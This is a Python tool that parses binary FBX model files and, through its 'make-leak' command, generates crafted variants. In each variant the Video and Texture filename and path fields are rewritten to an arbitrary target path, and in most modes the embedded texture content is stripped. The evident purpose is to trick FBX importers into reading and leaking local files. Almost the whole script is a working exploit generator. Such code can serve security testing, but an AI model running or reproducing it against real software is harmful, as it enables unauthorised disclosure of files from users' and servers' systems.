#!/usr/bin/env python3
from __future__ import annotations
from dataclasses import dataclass, field
from pathlib import Path
import struct, sys, zlib, argparse, hashlib
HEADER=b'Kaydara FBX Binary  \x00\x1a\x00'
NULLREC=b'\x00'*25
ARRAY_TYPES=set(b'fdilb') | {ord('F'),ord('D'),ord('I'),ord('L'),ord('Y'),ord('C'),ord('B')}
@dataclass
class Prop:
    typ: str
    val: object
    raw: bytes | None = None
@dataclass
class Node:
    name: str
    props: list[Prop]=field(default_factory=list)
    children: list['Node']=field(default_factory=list)
    start:int=0; end:int=0; child_block: bool=False

def parse_prop(data:bytes, off:int):
    typ=chr(data[off]); off0=off; off+=1
    if typ=='Y': val=struct.unpack_from('<h',data,off)[0]; off+=2
    elif typ=='C': val=bool(data[off]); off+=1
    elif typ=='I': val=struct.unpack_from('<i',data,off)[0]; off+=4
    elif typ=='F': val=struct.unpack_from('<f',data,off)[0]; off+=4
    elif typ=='D': val=struct.unpack_from('<d',data,off)[0]; off+=8
    elif typ=='L': val=struct.unpack_from('<q',data,off)[0]; off+=8
    elif typ in 'fdiBlb':
        n,enc,clen=struct.unpack_from('<III',data,off); off+=12
        payload=data[off:off+clen]; off+=clen
        val=(n,enc,payload)
    elif typ in 'SR':
        ln=struct.unpack_from('<I',data,off)[0]; off+=4
        raw=data[off:off+ln]; off+=ln
        val=raw
    else:
        raise ValueError(f'bad prop type {typ!r} at {off0}')
    return Prop(typ,val,data[off0:off]),off

def parse_nodes(data:bytes, off:int, stop:int):
    nodes=[]
    while off<stop:
        if off+25>len(data): break
        endoff,nprops,proplen=struct.unpack_from('<QQQ',data,off); namelen=data[off+24]
        if endoff==0 and nprops==0 and proplen==0 and namelen==0:
            off+=25; break
        start=off; off+=25
        name=data[off:off+namelen].decode('utf-8','replace'); off+=namelen
        props=[]; prop_start=off
        for _ in range(nprops):
            p,off=parse_prop(data,off); props.append(p)
        children=[]
        child_block = off < endoff
        if child_block:
            children,off=parse_nodes(data,off,endoff)
        # off should be endoff
        off=endoff
        nodes.append(Node(name,props,children,start,endoff,child_block))
    return nodes,off

def load(path):
    data=Path(path).read_bytes()
    if not data.startswith(HEADER): raise ValueError('not binary FBX')
    ver=struct.unpack_from('<I',data,23)[0]
    nodes,off=parse_nodes(data,27,len(data))
    return data,ver,nodes,off,data[off:]

def prop_bytes(p:Prop):
    t=p.typ
    if p.raw is not None and t not in ('S','R'):
        # raw preserved for numbers/arrays unless caller changed val and cleared raw
        return p.raw
    if t=='Y': return b'Y'+struct.pack('<h',int(p.val))
    if t=='C': return b'C'+bytes([1 if p.val else 0])
    if t=='I': return b'I'+struct.pack('<i',int(p.val))
    if t=='F': return b'F'+struct.pack('<f',float(p.val))
    if t=='D': return b'D'+struct.pack('<d',float(p.val))
    if t=='L': return b'L'+struct.pack('<q',int(p.val))
    if t in 'fdiBlb':
        n,enc,payload=p.val
        return t.encode()+struct.pack('<III',int(n),int(enc),len(payload))+payload
    if t in ('S','R'):
        raw=p.val if isinstance(p.val,(bytes,bytearray)) else str(p.val).encode()
        return t.encode()+struct.pack('<I',len(raw))+bytes(raw)
    raise ValueError(t)

def serialize_nodes(nodes:list[Node], start_off:int):
    out=bytearray(); cur=start_off
    for n in nodes:
        nameb=n.name.encode('utf-8')
        props=b''.join(prop_bytes(p) for p in n.props)
        child_start=cur+25+len(nameb)+len(props)
        child_bytes=b''
        if n.children or n.child_block:
            child_bytes=serialize_nodes(n.children,child_start)
            child_bytes += NULLREC
        endoff=cur+25+len(nameb)+len(props)+len(child_bytes)
        out += struct.pack('<QQQB', endoff, len(n.props), len(props), len(nameb))
        out += nameb + props + child_bytes
        cur=endoff
    return bytes(out)

def serialize(ver:int,nodes:list[Node],footer:bytes):
    body=serialize_nodes(nodes,27)+NULLREC
    return HEADER+struct.pack('<I',ver)+body+footer

def walk(nodes,depth=0):
    for n in nodes:
        yield depth,n
        yield from walk(n.children,depth+1)

def prop_str(p):
    if p.typ in ('S','R'):
        raw=p.val; s=raw.decode('utf-8','replace') if isinstance(raw,(bytes,bytearray)) else str(raw)
        return s
    return str(p.val)

def set_string_child(parent:Node, child_name:str, value:bytes|str):
    raw=value.encode() if isinstance(value,str) else value
    for c in parent.children:
        if c.name==child_name and c.props and c.props[0].typ=='S':
            c.props[0]=Prop('S',raw,None); return True
    parent.children.append(Node(child_name,[Prop('S',raw,None)],[])); return False

def find_nodes(nodes,name):
    return [n for _,n in walk(nodes) if n.name==name]

def remove_children(parent:Node,name:str):
    old=len(parent.children); parent.children=[c for c in parent.children if c.name!=name]; return old-len(parent.children)

def make_leak_variant(seed:Path, outfile:Path, target:str, mode:str):
    data,ver,nodes,off,footer=load(seed)
    # modify all Video/Texture nodes; one connected texture is enough, all is robust
    for _,n in walk(nodes):
        if n.name=='Video':
            # Properties70/P Path too
            if mode in ('video','both','video_keepcontent','both_keepcontent','emptycontent','all'):
                set_string_child(n,'Filename',target)
                set_string_child(n,'RelativeFilename',target)
                for c in n.children:
                    if c.name=='Properties70':
                        for pnode in c.children:
                            if pnode.name=='P' and pnode.props and prop_str(pnode.props[0])=='Path':
                                # P: Path,KString,XRefUrl,,value
                                if len(pnode.props)>=5: pnode.props[4]=Prop('S',target.encode(),None)
                if mode not in ('video_keepcontent','both_keepcontent'):
                    if mode=='emptycontent':
                        for c in n.children:
                            if c.name=='Content' and c.props and c.props[0].typ=='R': c.props[0]=Prop('R',b'',None)
                    else:
                        remove_children(n,'Content')
        if n.name=='Texture':
            if mode in ('texture','both','both_keepcontent','all'):
                set_string_child(n,'FileName',target)
                set_string_child(n,'RelativeFilename',target)
                set_string_child(n,'Media',target)
                # TextureName sometimes may matter but keep type name to avoid breaking identity
    out=serialize(ver,nodes,footer)
    outfile.write_bytes(out)
    return hashlib.sha256(out).hexdigest(), len(out)

def summary(path):
    data,ver,nodes,off,footer=load(path)
    print(f'{path} version={ver} roots={len(nodes)} footer={len(footer)} size={len(data)}')
    for d,n in walk(nodes):
        if n.name in ('Video','Texture','Filename','RelativeFilename','FileName','Content','Media'):
            ps=[]
            for p in n.props[:3]:
                if p.typ in ('S','R'):
                    v=p.val
                    if p.typ=='R': ps.append(f'R[{len(v)}] {bytes(v[:8]).hex()}')
                    else: ps.append(repr(bytes(v).decode('utf-8','replace')))
                else: ps.append(str(p.val))
            print('  '*d+n.name, ps, 'children', len(n.children))
if __name__=='__main__':
    ap=argparse.ArgumentParser()
    sub=ap.add_subparsers(dest='cmd',required=True)
    s=sub.add_parser('selfcheck'); s.add_argument('files',nargs='+')
    s2=sub.add_parser('summary'); s2.add_argument('file')
    m=sub.add_parser('make-leak'); m.add_argument('seed'); m.add_argument('outdir'); m.add_argument('target'); m.add_argument('--modes',default='video,texture,both,video_keepcontent,both_keepcontent,emptycontent,all')
    args=ap.parse_args()
    if args.cmd=='selfcheck':
        for f in args.files:
            data,ver,nodes,off,footer=load(f); out=serialize(ver,nodes,footer)
            print(f, 'byte_exact=', out==data, 'sha256=', hashlib.sha256(out).hexdigest(), 'len',len(out),len(data), 'footer',len(footer))
    elif args.cmd=='summary': summary(args.file)
    elif args.cmd=='make-leak':
        od=Path(args.outdir); od.mkdir(parents=True,exist_ok=True)
        for mode in args.modes.split(','):
            out=od/(Path(args.seed).stem+f'_leak_{mode}.fbx')
            h,l=make_leak_variant(Path(args.seed),out,args.target,mode)
            print(mode,out,l,h)
